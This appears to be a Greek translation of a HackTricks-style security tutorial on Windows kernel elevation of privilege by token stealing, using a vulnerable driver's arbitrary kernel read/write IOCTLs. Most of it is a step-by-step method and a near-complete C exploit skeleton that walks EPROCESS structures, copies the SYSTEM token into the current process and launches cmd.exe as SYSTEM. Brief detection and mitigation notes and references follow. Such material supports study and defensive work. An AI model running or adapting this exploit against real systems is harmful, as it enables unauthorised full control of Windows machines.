# <span class="translation-source-anchor" id="windows-kernel-eop-token-stealing-with-arbitrary-kernel-rw"></span>EoP στον πυρήνα των Windows: κλοπή διακριτικού με αυθαίρετη ανάγνωση/εγγραφή στον πυρήνα

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Επισκόπηση

Αν ένα ευάλωτο πρόγραμμα οδήγησης εκθέτει ένα IOCTL που παρέχει σε έναν εισβολέα δυνατότητα αυθαίρετης ανάγνωσης ή/και εγγραφής στον πυρήνα, η ανύψωση σε NT AUTHORITY\SYSTEM μπορεί συχνά να επιτευχθεί με κλοπή ενός διακριτικού πρόσβασης SYSTEM. Η τεχνική αντιγράφει τον δείκτη Token από το EPROCESS μιας διεργασίας SYSTEM στο EPROCESS της τρέχουσας διεργασίας.<sup>[[2]](#references)</sup>

Γιατί λειτουργεί:
- Κάθε διεργασία έχει μια δομή EPROCESS η οποία περιέχει, μεταξύ άλλων πεδίων, ένα Token (στην πραγματικότητα ένα EX_FAST_REF προς ένα αντικείμενο διακριτικού).
- Η διεργασία SYSTEM (PID 4) έχει ένα διακριτικό με ενεργοποιημένα όλα τα προνόμια.
- Η αντικατάσταση του EPROCESS.Token της τρέχουσας διεργασίας με τον δείκτη διακριτικού SYSTEM κάνει αμέσως την τρέχουσα διεργασία να εκτελείται ως SYSTEM.<sup>[[1]](#references)</sup>

> Οι μετατοπίσεις στο EPROCESS διαφέρουν ανάλογα με την έκδοση των Windows. Προσδιορίστε τις δυναμικά (σύμβολα) ή χρησιμοποιήστε σταθερές για τη συγκεκριμένη έκδοση. Επίσης, να θυμάστε ότι το EPROCESS.Token είναι EX_FAST_REF (τα 3 χαμηλότερα bit είναι σημαίες μετρητή αναφορών).

## <span class="translation-source-anchor" id="high-level-steps"></span>Βήματα σε γενικές γραμμές

1) Εντοπίστε τη βάση του ntoskrnl.exe και επιλύστε τη διεύθυνση του PsInitialSystemProcess.
   - Από τη λειτουργία χρήστη, χρησιμοποιήστε τα NtQuerySystemInformation(SystemModuleInformation) ή EnumDeviceDrivers για να λάβετε τις βάσεις των φορτωμένων προγραμμάτων οδήγησης.
   - Προσθέστε τη μετατόπιση του PsInitialSystemProcess (από σύμβολα/αντίστροφη μηχανική) στη βάση του πυρήνα για να βρείτε τη διεύθυνσή του.
2) Διαβάστε τον δείκτη στο PsInitialSystemProcess → πρόκειται για δείκτη πυρήνα προς το EPROCESS της SYSTEM.
3) Από το EPROCESS της SYSTEM, διαβάστε τις μετατοπίσεις των UniqueProcessId και ActiveProcessLinks για να διασχίσετε τη διπλά συνδεδεμένη λίστα δομών EPROCESS (ActiveProcessLinks.Flink/Blink), μέχρι να βρείτε το EPROCESS του οποίου το UniqueProcessId ισούται με το GetCurrentProcessId(). Διατηρήστε και τα δύο:
   - EPROCESS_SYSTEM (για τη SYSTEM)
   - EPROCESS_SELF (για την τρέχουσα διεργασία)
4) Διαβάστε την τιμή του διακριτικού SYSTEM: Token_SYS = *(EPROCESS_SYSTEM + TokenOffset).
   - Αποκρύψτε τα 3 χαμηλότερα bit: Token_SYS_masked = Token_SYS & ~0xF (συνήθως ~0xF ή ~0x7, ανάλογα με την έκδοση· σε x64 χρησιμοποιούνται τα 3 χαμηλότερα bit — μάσκα 0xFFFFFFFFFFFFFFF8).
5) Επιλογή A (συνήθης): Διατηρήστε τα 3 χαμηλότερα bit από το τρέχον διακριτικό σας και συνδυάστε τα με τον δείκτη της SYSTEM, ώστε να παραμείνει συνεπής ο ενσωματωμένος μετρητής αναφορών.
   - Token_ME = *(EPROCESS_SELF + TokenOffset)
   - Token_NEW = (Token_SYS_masked | (Token_ME & 0x7))
6) Εγγράψτε ξανά το Token_NEW στο (EPROCESS_SELF + TokenOffset) χρησιμοποιώντας την πρωτογενή δυνατότητα εγγραφής στον πυρήνα.
7) Η τρέχουσα διεργασία σας εκτελείται πλέον ως SYSTEM. Προαιρετικά, εκκινήστε ένα νέο cmd.exe ή powershell.exe για επιβεβαίωση.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="pseudocode"></span>Ψευδοκώδικας

Παρακάτω παρατίθεται ένας σκελετός που χρησιμοποιεί μόνο δύο IOCTL από ένα ευάλωτο πρόγραμμα οδήγησης: ένα για ανάγνωση 8 byte από τον πυρήνα και ένα για εγγραφή 8 byte στον πυρήνα. Αντικαταστήστε τα με το περιβάλλον εργασίας του προγράμματος οδήγησής σας.<sup>[[1]](#references)</sup>

```c
#include <Windows.h>
#include <Psapi.h>
#include <stdint.h>

// Device + IOCTLs are driver-specific
#define DEV_PATH   "\\\\.\\VulnDrv"
#define IOCTL_KREAD  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KWRITE CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Version-specific (examples only – resolve per build!)
static const uint32_t Off_EPROCESS_UniquePid    = 0x448; // varies
static const uint32_t Off_EPROCESS_Token        = 0x4b8; // varies
static const uint32_t Off_EPROCESS_ActiveLinks  = 0x448 + 0x8; // often UniquePid+8, varies

BOOL kread_qword(HANDLE h, uint64_t kaddr, uint64_t *out) {
    struct { uint64_t addr; } in; struct { uint64_t val; } outb; DWORD ret;
    in.addr = kaddr; return DeviceIoControl(h, IOCTL_KREAD, &in, sizeof(in), &outb, sizeof(outb), &ret, NULL) && (*out = outb.val, TRUE);
}
BOOL kwrite_qword(HANDLE h, uint64_t kaddr, uint64_t val) {
    struct { uint64_t addr, val; } in; DWORD ret;
    in.addr = kaddr; in.val = val; return DeviceIoControl(h, IOCTL_KWRITE, &in, sizeof(in), NULL, 0, &ret, NULL);
}

// Get ntoskrnl base (one option)
uint64_t get_nt_base(void) {
    LPVOID drivers[1024]; DWORD cbNeeded;
    if (EnumDeviceDrivers(drivers, sizeof(drivers), &cbNeeded) && cbNeeded >= sizeof(LPVOID)) {
        return (uint64_t)drivers[0]; // first is typically ntoskrnl
    }
    return 0;
}

int main(void) {
    HANDLE h = CreateFileA(DEV_PATH, GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return 1;

    // 1) Resolve PsInitialSystemProcess
    uint64_t nt = get_nt_base();
    uint64_t PsInitialSystemProcess = nt + /*offset of symbol*/ 0xDEADBEEF; // resolve per build

    // 2) Read SYSTEM EPROCESS
    uint64_t EPROC_SYS; kread_qword(h, PsInitialSystemProcess, &EPROC_SYS);

    // 3) Walk ActiveProcessLinks to find current EPROCESS
    DWORD myPid = GetCurrentProcessId();
    uint64_t cur = EPROC_SYS; // list is circular
    uint64_t EPROC_ME = 0;
    do {
        uint64_t pid; kread_qword(h, cur + Off_EPROCESS_UniquePid, &pid);
        if ((DWORD)pid == myPid) { EPROC_ME = cur; break; }
        uint64_t flink; kread_qword(h, cur + Off_EPROCESS_ActiveLinks, &flink);
        cur = flink - Off_EPROCESS_ActiveLinks; // CONTAINING_RECORD
    } while (cur != EPROC_SYS);

    // 4) Read tokens
    uint64_t tok_sys, tok_me;
    kread_qword(h, EPROC_SYS + Off_EPROCESS_Token, &tok_sys);
    kread_qword(h, EPROC_ME  + Off_EPROCESS_Token, &tok_me);

    // 5) Mask EX_FAST_REF low bits and splice refcount bits
    uint64_t tok_sys_mask = tok_sys & ~0xF; // or ~0x7 on some builds
    uint64_t tok_new = tok_sys_mask | (tok_me & 0x7);

    // 6) Write back
    kwrite_qword(h, EPROC_ME + Off_EPROCESS_Token, tok_new);

    // 7) We are SYSTEM now
    system("cmd.exe");
    return 0;
}
```

Notes:
- Μετατοπίσεις: Χρησιμοποιήστε το `dt nt!_EPROCESS` του WinDbg με τα PDB του συστήματος-στόχου ή έναν φορτωτή συμβόλων κατά τον χρόνο εκτέλεσης, για να βρείτε τις σωστές μετατοπίσεις. Μην τις ορίσετε στα τυφλά ως σταθερές.
- Μάσκα: Στο x64, το token είναι ένα EX_FAST_REF· τα 3 κατώτερα bit είναι bit μετρητή αναφορών. Διατηρώντας τα αρχικά κατώτερα bit του token σας, αποφεύγετε άμεσες ασυνέπειες στον μετρητή αναφορών.
- Σταθερότητα: Προτιμήστε να αυξήσετε τα προνόμια της τρέχουσας διεργασίας· αν αυξήσετε τα προνόμια ενός βοηθητικού προγράμματος σύντομης διάρκειας, μπορεί να χάσετε τα δικαιώματα SYSTEM όταν αυτό τερματιστεί.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="detection--mitigation"></span>Ανίχνευση και μετριασμός
- Η φόρτωση ανυπόγραφων ή μη έμπιστων προγραμμάτων οδήγησης τρίτων κατασκευαστών που εκθέτουν ισχυρά IOCTL είναι η βασική αιτία.
- Η λίστα αποκλεισμού προγραμμάτων οδήγησης πυρήνα (HVCI/CI), το DeviceGuard και οι κανόνες μείωσης επιφάνειας επίθεσης μπορούν να αποτρέψουν τη φόρτωση ευάλωτων προγραμμάτων οδήγησης.
- Τα συστήματα EDR μπορούν να παρακολουθούν ύποπτες ακολουθίες IOCTL που υλοποιούν αυθαίρετη ανάγνωση/εγγραφή, καθώς και αντικαταστάσεις token.

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [HTB Reaper: Διαρροή μέσω συμβολοσειράς μορφοποίησης + υπερχείλιση buffer στοίβας → ROP με VirtualAlloc (RCE) και κλοπή token πυρήνα](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [2] [FuzzySecurity – Ανάπτυξη exploits πυρήνα Windows (παραδείγματα κλοπής token)](https://www.fuzzysecurity.com/tutorials/expDev/17.html)

{{#include ../../banners/hacktricks-training.md}}
